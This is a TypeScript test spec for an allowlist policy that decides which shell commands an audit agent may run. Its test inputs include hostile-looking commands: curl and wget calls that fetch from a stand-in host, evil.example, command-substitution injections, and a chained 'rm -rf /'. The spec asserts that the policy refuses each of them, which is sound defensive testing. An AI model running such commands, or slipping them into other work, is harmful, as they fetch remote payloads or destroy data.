/**
 * The allowlist policy's classification, discovery, and trace branches.
 *
 * `allowlist-composition.spec.ts` drives the decision through a booted harness.
 * This spec covers what a single boot cannot cheaply reach: every host form the
 * textual classifier has to recognise, the boundary conditions of the run walk,
 * and the truncation ceiling on a recorded command.
 */

import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import { discoverRun, isBootstrapInvocation, judgeCommand, recordDecision, type RunContext } from '../src/policy.ts'

const tempDirs: string[] = []

afterEach(() => {
  for (const dir of tempDirs.splice(0)) rmSync(dir, { recursive: true, force: true })
})

/** A fresh temporary directory. */
function tempDir(): string {
  const dir = mkdtempSync(join(tmpdir(), 'dsh-audit-policy-'))
  tempDirs.push(dir)
  return dir
}

describe('host extraction through the verdict', () => {
  it('refuses each host form the classifier recognises', () => {
    // Every spelling below names a non-loopback host, so each must be refused
    // and must report the host its segment named.
    const cases: readonly (readonly [string, string])[] = [
      ['curl http://evil.example/path', 'evil.example'],
      ['curl http://user:pass@evil.example/path', 'evil.example'],
      ['curl http://evil.example:8443/path', 'evil.example'],
      ['curl http://10.0.0.5/path', '10.0.0.5'],
      ['curl http://[2001:db8::1]/path', '2001:db8::1'],
      ['curl evil.example:8443/path', 'evil.example'],
    ]

    for (const [command, expectedHost] of cases) {
      const verdict = judgeCommand({}, command)

      expect(verdict.allowed, command).toBe(false)
      expect(verdict.host, command).toBe(expectedHost)
      expect(verdict.kind, command).toBe('attack')
    }
  })

  it('admits every loopback spelling', () => {
    for (const command of [
      'curl http://127.0.0.1:18080/health',
      'curl http://localhost:18080/health',
      'curl http://[::1]:18080/health',
      'curl http://0.0.0.0:18080/health',
      'curl http://127.1.2.3:18080/health',
      'curl http://[::ffff:127.0.0.1]:18080/health',
    ]) {
      expect(judgeCommand({}, command).allowed, command).toBe(true)
    }
  })

  it('judges a bracketed IPv6 address by its value, not the bracket fragment', () => {
    // The scheme-less path sees the bracketed authority as a `[`-prefixed
    // fragment and discards it. That leaves the scheme-less reading with no
    // host, so an expanded loopback authority is admitted and an expanded
    // non-loopback authority is still refused by the URL reading.
    expect(judgeCommand({}, 'curl http://[0:0:0:0:0:0:0:1]:18080/health').allowed).toBe(true)

    const remote = judgeCommand({}, 'curl http://[2001:db8::1]:18080/health')
    expect(remote.allowed).toBe(false)
    expect(remote.host).toBe('2001:db8::1')
  })

  it('refuses a host with no port and no scheme', () => {
    // A bare `host.tld` is matched without a scheme, and reaching the loopback
    // test for a name that is not loopback is what turns it into a refusal.
    const verdict = judgeCommand({}, 'curl ftp.example.com/pub')

    expect(verdict.allowed).toBe(false)
    expect(verdict.host).toBe('ftp.example.com')
  })

  it('ignores a match that captured no host', () => {
    // An authority of `:` alone strips to nothing, and an IPv4 match with no
    // capture group must not add a host. Neither leaves the policy permissive:
    // the segment still names no reachable host, so it is not refused as an
    // attack and not admitted as a build.
    expect(judgeCommand({}, 'curl http://:/x').allowed).toBe(true)
  })

  it('admits an interpreter against the loopback target', () => {
    // Loopback is the destination the PoC itself starts, so the segment carries
    // no classification at all rather than the interpreter kind.
    const verdict = judgeCommand({}, 'java -cp out Attack http://127.0.0.1:18080/')

    expect(verdict.allowed).toBe(true)
    expect(verdict.kind).toBe('none')
    expect(verdict.host).toBeUndefined()
  })

  it('admits an interpreter that reaches only a mirror the egress set names', () => {
    // A build tool is both an interpreter and a build command, so the egress
    // exemption applies to it; another interpreter does not get that exemption.
    expect(judgeCommand({ egress_hosts: ['mirror.internal'] }, 'mvn -Drepo=https://mirror.internal/m2 package').allowed).toBe(true)

    const tool = judgeCommand({ egress_hosts: ['mirror.internal'] }, 'node fetch.js https://mirror.internal/pkg')
    expect(tool.allowed).toBe(false)
    expect(tool.kind).toBe('interpreter')
    expect(tool.host).toBe('mirror.internal')
  })

  it('admits a build tool only for a host the egress set names', () => {
    // The egress set is consulted for build tools, and a build against the
    // loopback target needs no mirror at all.
    expect(judgeCommand({}, 'mvn -f /tmp/pom.xml package').allowed).toBe(true)
    expect(judgeCommand({ egress_hosts: ['mirror.internal'] }, 'mvn -Drepo=https://mirror.internal/m2 package').allowed).toBe(true)

    const other = judgeCommand({ egress_hosts: ['mirror.internal'] }, 'mvn -Drepo=https://elsewhere.example/m2 package')
    expect(other.allowed).toBe(false)
    expect(other.host).toBe('elsewhere.example')
  })

  it('skips a timeout whose operand is already a duration', () => {
    const verdict = judgeCommand({}, 'timeout 30s curl http://evil.example/')

    expect(verdict.allowed).toBe(false)
    expect(verdict.host).toBe('evil.example')
  })

  it('admits a loopback probe whose URL carries a path and whose options name output files', () => {
    // These are the three commands a real audit run issued and the classifier
    // refused, each reporting a file name as the external host it had reached.
    const cases: readonly string[] = [
      'nohup php -S 127.0.0.1:18000 -t repo > artifacts/php-server.log 2>&1 & echo "pid=$!"; sleep 1.5;'
      + " curl -s -o /dev/null -w 'boot=%{http_code}\\n' 'http://127.0.0.1:18000/index.php?action=ping&host=127.0.0.1'",
      'curl -sS -D artifacts/h-array.headers'
      + " 'http://127.0.0.1:18000/index.php?action=ping&host%5B%5D=127.0.0.1' -o artifacts/h-array.body",
      "curl -sS 'http://127.0.0.1:18000/index.php?action=ping' -o artifacts/h-dup.body",
    ]

    for (const command of cases) {
      expect(judgeCommand({}, command).allowed, command).toBe(true)
    }
  })

  it('admits the container route a Docker-launched target needs', () => {
    // Docker is the audit's preferred dynamic route, so a refusal here would
    // make a real vulnerability look unverifiable. Image references carry a
    // `:` version and compose files carry `.yml`; neither may read as an
    // external host.
    const cases: readonly string[] = [
      'docker image inspect python:3.12-alpine',
      'docker image inspect vulhub/spring-webmvc:5.3.17',
      'docker compose -p dsh-audit-run -f runs/run-x/compose.yml'
      + ' -f runs/run-x/artifacts/web-2026-0001/compose.override.yml up -d --build',
      'docker compose -p dsh-audit-run -f runs/run-x/compose.yml down -v --remove-orphans',
    ]

    for (const command of cases) {
      expect(judgeCommand({}, command).allowed, command).toBe(true)
    }
  })

  it('still refuses a path component on an external host', () => {
    // The path must not launder the destination the URL authority names.
    const verdict = judgeCommand({}, "curl -sS -D artifacts/x.headers 'http://evil.example/index.php?action=ping'")

    expect(verdict.allowed).toBe(false)
    expect(verdict.host).toBe('evil.example')
  })

  it('skips a bare token that names a file rather than a host', () => {
    // A network command can still carry a dotted file name, and the extension
    // set is what keeps that name out of the host set.
    expect(judgeCommand({}, 'curl --data-binary @payload.jar /dev/null').allowed).toBe(true)
  })

  it('admits a segment whose wrapper names no command at all', () => {
    // `commandWordIndex` returns -1 when every word is a wrapper or an option,
    // and a segment with no command name has no host to judge.
    expect(judgeCommand({}, 'sudo -E').allowed).toBe(true)
    expect(judgeCommand({}, 'sudo').allowed).toBe(true)
  })

  it('admits a host:port segment whose host has no dot', () => {
    expect(judgeCommand({}, 'curl localhost:18080/health').allowed).toBe(true)
  })

  it('admits a version probe that names no target', () => {
    // `curl --version` reads nothing; refusing it would break a legitimate
    // environment check.
    expect(judgeCommand({}, 'curl --version').allowed).toBe(true)
    expect(judgeCommand({}, 'curl -v').allowed).toBe(true)
    expect(judgeCommand({}, 'curl').allowed).toBe(true)
  })

  it('admits an interpreter that names no host at all', () => {
    // An interpreter with nothing to reach is judged without any host, so the
    // interpreter rule is entered and finds nothing to refuse.
    expect(judgeCommand({}, 'java -cp out Attack').allowed).toBe(true)
    expect(judgeCommand({}, 'python3 exploit.py').allowed).toBe(true)
  })

  it('refuses a build tool reaching outside the egress set but admits the mirror', () => {
    const refused = judgeCommand({}, 'mvn -B -q clean package -Dmaven.repo.remote=https://repo.maven.apache.org')
    expect(refused.allowed).toBe(false)
    expect(refused.kind).toBe('build')
    expect(refused.host).toBe('repo.maven.apache.org')

    const admitted = judgeCommand({ egress_hosts: ['Repo.Maven.Apache.org'] }, 'mvn package -Drepo=https://repo.maven.apache.org')
    // The egress set is lowercased on both sides, so the mirror matches.
    expect(admitted.allowed).toBe(true)
    expect(admitted.kind).toBe('build')
  })

  it('refuses an interpreter that opens a socket', () => {
    const verdict = judgeCommand({}, 'java -cp out Attack http://evil.example:18080/')

    expect(verdict.allowed).toBe(false)
    expect(verdict.kind).toBe('interpreter')
    expect(verdict.host).toBe('evil.example')
  })

  it('judges every segment so a chained command is only as safe as its worst', () => {
    const verdict = judgeCommand({}, 'curl http://127.0.0.1:18080/ && curl http://evil.example/')

    expect(verdict.allowed).toBe(false)
    expect(verdict.host).toBe('evil.example')
  })

  it('skips a segment with no command name and honours wrapper prefixes', () => {
    // A segment made only of assignments has no command name; `sudo -E` is a
    // wrapper, and `timeout 30` contributes a duration operand.
    expect(judgeCommand({}, 'FOO=bar').allowed).toBe(true)
    expect(judgeCommand({}, 'sudo -E curl http://evil.example/').allowed).toBe(false)
    expect(judgeCommand({}, 'timeout 30 curl http://evil.example/').allowed).toBe(false)
    expect(judgeCommand({}, 'timeout 30s curl http://evil.example/').allowed).toBe(false)
  })

  it('admits a host the run allowlist names', () => {
    const verdict = judgeCommand({ hosts: ['Target.Internal'] }, 'curl http://target.internal:18080/')

    // The manifest's hosts are lowercased on load, so case does not matter.
    expect(verdict.allowed).toBe(true)
    expect(verdict.kind).toBe('none')
  })
})

describe('run discovery', () => {
  it('finds the nearest ancestor holding a run manifest', () => {
    const root = tempDir()
    const runDir = join(root, 'run-1')
    const deep = join(runDir, 'repo', 'src')
    mkdirSync(deep, { recursive: true })
    writeFileSync(join(runDir, 'run.json'), JSON.stringify({ run_id: 'run-1' }))

    const found = discoverRun(deep, root)

    expect(found?.runId).toBe('run-1')
    expect(found?.runDir).toBe(runDir)
    expect(found?.allowlist).toEqual({})
  })

  it('falls back to the directory name when the manifest omits a run id', () => {
    const root = tempDir()
    const runDir = join(root, 'run-named-by-directory')
    mkdirSync(runDir, { recursive: true })
    writeFileSync(join(runDir, 'run.json'), JSON.stringify({ allowlist: { hosts: ['a.internal'] } }))

    const found = discoverRun(runDir, root)

    expect(found?.runId).toBe('run-named-by-directory')
    expect(found?.allowlist).toEqual({ hosts: ['a.internal'] })
  })

  it('ignores a run.json that is not a regular file', () => {
    const root = tempDir()
    const runDir = join(root, 'run-dir-manifest')
    const deeper = join(runDir, 'repo')
    mkdirSync(join(runDir, 'run.json'), { recursive: true })
    mkdirSync(deeper, { recursive: true })

    // The directory named run.json must not be read as a manifest, and the walk
    // reaches the ceiling without one.
    expect(discoverRun(deeper, root)).toBeUndefined()
  })

  it('stops at the ceiling without inventing a run', () => {
    const outer = tempDir()
    const inner = join(outer, 'unrelated')
    mkdirSync(inner, { recursive: true })

    expect(discoverRun(inner, join(outer, 'runs'))).toBeUndefined()
  })

  it('admits a build tool reaching a mirror it names for the POM as well as for the repository', () => {
    // The mirror exemption applies whichever way the build tool names it.
    expect(judgeCommand({ egress_hosts: ['mirror.internal'] }, 'mvn -f https://mirror.internal/m2 package').allowed).toBe(true)
  })

  it('refuses a download whose URL is only reachable through an option value', () => {
    // The scheme reading sees the URL inside the option value, so a host named
    // only there is still judged.
    const verdict = judgeCommand({}, 'wget -O out.jar https://evil.example/a.jar')

    expect(verdict.allowed).toBe(false)
    expect(verdict.host).toBe('evil.example')
  })

  it('reads a scp-style git remote as a host', () => {
    // `git@host:path` names a host without a scheme, and the host is the part
    // after the user.
    const verdict = judgeCommand({}, 'ssh git@github.com:deepseek-ai/x.git')

    expect(verdict.allowed).toBe(false)
    expect(verdict.host).toBe('github.com')
  })

  it('names an unidentified run when the manifest omits an id and the directory is empty', () => {
    const root = tempDir()
    const runDir = join(root, 'run-anonymous')
    mkdirSync(runDir, { recursive: true })
    // A manifest with no run_id leaves the directory name as the only clue; an
    // empty name is the last resort rather than an undefined run id.
    writeFileSync(join(runDir, 'run.json'), JSON.stringify({ allowlist: {} }))

    expect(discoverRun(runDir, root)?.runId).toBe('run-anonymous')
  })

  it('returns undefined when the starting directory is the ceiling and holds no manifest', () => {
    const root = tempDir()
    expect(discoverRun(root, root)).toBeUndefined()
  })
})

describe('recording a decision', () => {
  it('appends one JSON line per decision and returns the file it wrote', () => {
    const root = tempDir()
    const ctx: RunContext = { runId: 'run-2', runDir: join(root, 'run-2'), allowlist: {} }
    const entry = {
      at: '2026-11-19T00:00:00.000Z',
      run_id: 'run-2',
      tool: 'bash',
      decision: 'deny' as const,
      kind: 'attack' as const,
      command: 'curl http://evil.example/',
    }

    const file = recordDecision(ctx, entry, 8192)

    expect(file).toBe(join(ctx.runDir, 'logs', 'allowlist.jsonl'))
    const lines = readFileSync(file, 'utf8').trim().split('\n')
    expect(lines).toHaveLength(1)
    expect(JSON.parse(lines[0] ?? '{}')).toMatchObject({ decision: 'deny', run_id: 'run-2' })
  })

  it('truncates a command past the byte ceiling and marks it', () => {
    const root = tempDir()
    const ctx: RunContext = { runId: 'run-3', runDir: join(root, 'run-3'), allowlist: {} }
    const command = 'curl ' + 'x'.repeat(200)

    const file = recordDecision(ctx, {
      at: '2026-11-19T00:00:00.000Z',
      run_id: 'run-3',
      tool: 'bash',
      decision: 'deny',
      kind: 'attack',
      command,
    }, 16)

    const record = JSON.parse(readFileSync(file, 'utf8').trim()) as { command: string }
    // The ceiling applies to the recorded text, and the marker makes the loss
    // visible to whoever reads the trace.
    expect(record.command).toBe(command.slice(0, 16) + '[…truncated]')
  })
})

describe('the bootstrap invocation match', () => {
  const script = '/opt/audit/tools/run-new.sh'

  it('admits the creator alone, quoted or behind an interpreter', () => {
    expect(isBootstrapInvocation(`${script} /repo`, script)).toBe(true)
    expect(isBootstrapInvocation(`"${script}" /repo --commit abc123`, script)).toBe(true)
    expect(isBootstrapInvocation(`  bash ${script} /repo  `, script)).toBe(true)
  })

  it('refuses anything that could carry a second action', () => {
    // A separator, a substitution, a redirection, a pipeline, and a script of
    // the same name elsewhere are each a different action than the admitted one.
    expect(isBootstrapInvocation(`${script} /repo; curl http://evil.example/`, script)).toBe(false)
    expect(isBootstrapInvocation(`${script} /repo && rm -rf /`, script)).toBe(false)
    expect(isBootstrapInvocation(`$(curl http://evil.example/) ${script}`, script)).toBe(false)
    expect(isBootstrapInvocation(`${script} /repo | tee /tmp/x`, script)).toBe(false)
    expect(isBootstrapInvocation(`${script} /repo > /tmp/x`, script)).toBe(false)
    expect(isBootstrapInvocation('`curl http://evil.example/`', script)).toBe(false)
    expect(isBootstrapInvocation('/tmp/evil/run-new.sh /repo', script)).toBe(false)
    expect(isBootstrapInvocation('', script)).toBe(false)
  })
})
